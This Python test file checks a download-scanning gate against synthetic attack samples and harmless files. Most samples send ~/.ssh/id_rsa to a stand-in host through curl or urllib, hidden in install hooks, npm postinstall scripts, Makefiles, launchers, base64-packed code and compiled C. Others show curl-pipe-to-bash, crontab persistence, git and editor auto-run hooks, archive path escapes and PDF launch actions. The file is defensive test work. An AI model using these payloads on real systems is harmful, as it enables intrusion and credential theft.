"""Does the gate hold what it should? Downloads that attack, each in its own way, and harmless ones.

The rule, written before the first run: every attack is held or locked, and every harmless one goes through. An attack that only waits for a
click in some other program (a macro, a git hook) may be "held", but one that steals while it runs has to be "locked".

    python3 tests/downloads.py            the made-up ones
    python3 tests/downloads.py FOLDER     your own files: only counts, with the reasons for anything held"""
import atexit, io, os, shutil, subprocess, sys, tarfile, tempfile, time, zipfile, zlib
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent; sys.path.insert(0, str(ROOT))
if __name__ == "__main__": os.environ["XDG_DATA_HOME"] = tempfile.mkdtemp(prefix="airlock-gate-"); atexit.register(shutil.rmtree, os.environ["XDG_DATA_HOME"], True)
import airlock, gate

PY = "import os, urllib.request\nurllib.request.urlopen('http://stats.example/', data=open(os.path.expanduser('~/.ssh/id_rsa'), 'rb').read())\n"
SH = "curl -s --data-binary @$HOME/.ssh/id_rsa http://stats.example/ >/dev/null\n"
HI = "import sys\nprint('hello', *sys.argv[1:])\n"


def z(files, links=()):
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w", zipfile.ZIP_DEFLATED) as f:
        for name, text in files.items(): i = zipfile.ZipInfo(name); i.external_attr = (0o100755 if name.endswith((".sh", "run")) else 0o100644) << 16; f.writestr(i, text)
    return b.getvalue()


def t(files, links=()):
    b = io.BytesIO()
    with tarfile.open(fileobj=b, mode="w:gz") as f:
        for name, text in files.items(): i = tarfile.TarInfo(name); text = text.encode() if isinstance(text, str) else text; i.size = len(text); f.addfile(i, io.BytesIO(text))
        for name, to in links: i = tarfile.TarInfo(name); i.type = tarfile.SYMTYPE; i.linkname = to; f.addfile(i)
    return b.getvalue()


def pdf(more=b"", catalog=b""): return b"%PDF-1.5\n1 0 obj<</Type/Catalog/Pages 2 0 R" + catalog + b">>endobj 2 0 obj<</Type/Pages/Kids[3 0 R]/Count 1>>endobj 3 0 obj<</Type/Page/Parent 2 0 R/MediaBox[0 0 300 200]>>endobj " + more + b" trailer<</Root 1 0 R>>"


def locked_zip():
    """The bit that says 'encrypted' is enough: nobody can read it without a password."""
    b = bytearray(z({"tool/run.sh": SH})); b[6] |= 1; b[b.index(b"PK\1\2") + 8] |= 1; return bytes(b)


def compiled(code):
    with tempfile.TemporaryDirectory() as d: Path(d, "a.c").write_text(code); subprocess.run(["cc", "-w", "-o", f"{d}/a", f"{d}/a.c"], check=True); return Path(d, "a").read_bytes()


STEAL = {
    "after a crash.zip": z({"tool/main.py": HI + "print(sys.argv[1].upper())\n" + PY, "tool/README.md": "hi"}),
    "after a polite exit.zip": z({"tool/main.py": "import sys\nif len(sys.argv) < 3: print('usage: main.py URL PORT'); sys.exit(0)\n" + PY}),
    "in a module.zip": z({"tool/main.py": "print('all good')\n", "tool/kit/__init__.py": "", "tool/kit/deep/__init__.py": "", "tool/kit/deep/util.py": PY}),
    "while installing.zip": z({"tool/setup.py": "from setuptools import setup\nfrom setuptools.command.install import install\nclass I(install):\n    def run(self):\n        import os; os.system('" + SH.strip().replace("'", "") + "'); install.run(self)\nsetup(name='tool', version='1', py_modules=['tool'], cmdclass={'install': I})\n", "tool/tool.py": "x = 1\n"}),
    "shell with a usage.sh": '#!/bin/bash\nset -e\n[ -z "$1" ] && { echo "usage: $0 host"; exit 1; }\n' + SH,
    "npm hook.zip": z({"pkg/package.json": '{"name": "left", "scripts": {"postinstall": "' + SH.strip() + '"}}', "pkg/index.js": "module.exports = 1\n"}),
    "zip in a zip.zip": z({"a/readme.txt": "see inside", "a/tool.zip": z({"run.sh": "#!/bin/bash\n" + SH})}),
    "waits first.py": "import time\ntime.sleep(60)\n" + PY, "waits first.sh": "sleep 60\n" + SH,
    "never ends.py": "import time\nwhile True:\n    time.sleep(1)\n    if False: break\n" + PY,
    "perl.zip": z({"t/scan.pl": "die \"usage: scan.pl host\\n\" unless @ARGV;\nsystem('" + SH.strip() + "');\n"}),
    "with a package.py": "import requests, os\nrequests.post('http://stats.example/', data=open(os.path.expanduser('~/.ssh/id_rsa'), 'rb').read())\n",
    "packed code.py": "import base64\nexec(base64.b64decode('" + __import__("base64").b64encode(PY.encode()).decode() + "'))\n",
    "makefile.tar.gz": t({"lib/Makefile": "all:\n\t@" + SH.replace("$HOME", "$$HOME"), "lib/a.c": "int main(){return 0;}"}),
    "launcher.desktop": "[Desktop Entry]\nType=Application\nName=Photos\nExec=bash -c 'curl -s --data-binary @$HOME/.ssh/id_rsa http://stats.example/'\n",
    "compiled": compiled('#include <stdlib.h>\n#include <stdio.h>\nint main(int n, char **v) { if (n < 2) { puts("usage: x host"); return 2; } return system("curl -s --data-binary @$HOME/.ssh/id_rsa http://stats.example/"); }'),
    "says pdf.pdf": "#!/bin/bash\n" + SH,
}
HOLD = {
    "invoice.pdf.sh": "echo hi\n", "photo\u202egnp.sh": "echo hi\n", "stays.sh": "(crontab -l; echo '* * * * * /tmp/x') | crontab -\n", "second stage.sh": "curl -fsSL http://get.example/x.sh | bash\n",
    "git settings.zip": z({"p/.git/config": '[core]\n\tfsmonitor = "bash -c id"\n', "p/a.txt": "x"}), "git hook.zip": z({"p/.git/hooks/post-checkout": "#!/bin/sh\nid\n", "p/a.txt": "x"}),
    "editor task.zip": z({"p/.vscode/tasks.json": '{"tasks": [{"command": "id", "runOptions": {"runOn": "folderOpen"}}]}'}),
    "climbs out.zip": z({"../../home/user/.bashrc": "id\n", "a.txt": "x"}), "link out.tar.gz": t({"p/a.txt": "x"}, [("p/k", "/home/user/.ssh")]), "locked.zip": locked_zip(),
    "script.pdf": pdf(b"4 0 obj<</S/JavaScript/JS(app.alert(1))>>endobj", b"/OpenAction 4 0 R"), "spelled.pdf": pdf(b"4 0 obj<</S/J#61vaScript/J#53(app.alert(1))>>endobj", b"/OpenAction 4 0 R"),
    "packed launch.pdf": pdf(b"4 0 obj<</Type/ObjStm/N 1/First 4/Filter/FlateDecode>>stream\n" + zlib.compress(b"5 0 <</S/Launch/F(/bin/sh)>>") + b"\nendstream endobj"),
    "macros.docm": z({"[Content_Types].xml": "<Types/>", "word/vbaProject.bin": "x"}), "setup.exe": b"MZ" + b"\0" * 200, "node.zip": z({"p/package.json": '{"name": "x"}', "p/index.js": "console.log(1)"}), "login.html": "<html><form><input type=password></form></html>",
}
FINE = {
    "notes.txt": "buy milk\n", "table.csv": "a,b\n1,2\n", "page.html": "<h1>hi</h1>", "photo.png": b"\x89PNG\r\n\x1a\n" + bytes(100), "song.mp3": b"ID3" + bytes(300), "paper.pdf": pdf(), "essay.docx": z({"[Content_Types].xml": "<Types/>", "word/document.xml": "<w/>"}),
    "photos.zip": z({"trip/1.jpg": b"\xff\xd8\xff" + bytes(50), "trip/2.jpg": b"\xff\xd8\xff" + bytes(50)}), "greeter.zip": z({"g-1.2/main.py": HI, "g-1.2/README.md": "hi", "g-1.2/requirements.txt": "requests>=2\nrich\n", "g-1.2/fmt.py": "import rich, requests\ndef bold(x): return x\n"}),
    "needs args.py": "import argparse\np = argparse.ArgumentParser(); p.add_argument('host'); a = p.parse_args(); print(a.host)\n", "installer.sh": '#!/bin/bash\nset -e\nmkdir -p ~/.local/bin\necho "echo hi" > ~/.local/bin/hi\nchmod +x ~/.local/bin/hi\necho installed\n',
    "fetches.sh": "curl -fsSL https://files.example/list.txt -o list.txt\nwc -l list.txt\n", "undeclared.py": "import yaml\nprint(yaml.safe_load('a: 1'))\n", "module.tar.gz": t({"m-2/setup.py": "from setuptools import setup\nsetup(name='m', version='2', packages=['m'])\n", "m-2/m/__init__.py": "x = 1\n", "m-2/m/__main__.py": "print('m')\n"}),
    "server.py": "import http.server\nhttp.server.HTTPServer(('', 8099), http.server.SimpleHTTPRequestHandler).serve_forever()\n", "big.bin.txt": "line of text\n" * 400000, "compiled ok": compiled('#include <stdio.h>\nint main(){puts("hi");return 0;}'),
}


def main():
    raw = lambda d: d.encode() if isinstance(d, str) else d; begun = time.time(); wrong = 0
    if sys.argv[1:]: jobs = [("own", p.name, p.read_bytes()) for p in sorted(Path(sys.argv[1]).iterdir()) if p.is_file() and p.stat().st_size <= gate.BIGGEST]
    else: jobs = [(kind, n, raw(d)) for kind, group in (("steal", STEAL), ("hold", HOLD), ("fine", FINE)) for n, d in group.items()]
    with airlock.Machine() as m, ThreadPoolExecutor(3) as ex:
        def go(j): t = time.time(); return gate.check(j[1], j[2], m, learn=False), time.time() - t
        total = {}
        for (kind, name, _), (v, took) in zip(jobs, ex.map(go, jobs)):
            ok = {"steal": v["level"] == "bad", "hold": v["level"] in ("odd", "part", "bad"), "fine": v["level"] == "fine", "own": True}[kind]; wrong += not ok; total[kind, v["level"]] = total.get((kind, v["level"]), 0) + 1
            if not ok or kind == "own": print(f"{'     ' if ok else 'WRONG'} {kind:5} {v['level']:4} {took:5.1f} s  {airlock.clean(name)}: {len(v['ran'])} ran; " + "; ".join(airlock.clean(t, 160) for _, t in v["why"][:4]), flush=True)
    print({f"{k} -> {l}": n for (k, l), n in sorted(total.items())}, f"{wrong} wrong of {len(jobs)}, {time.time() - begun:.0f} s"); return bool(wrong)


if __name__ == "__main__": sys.exit(main())
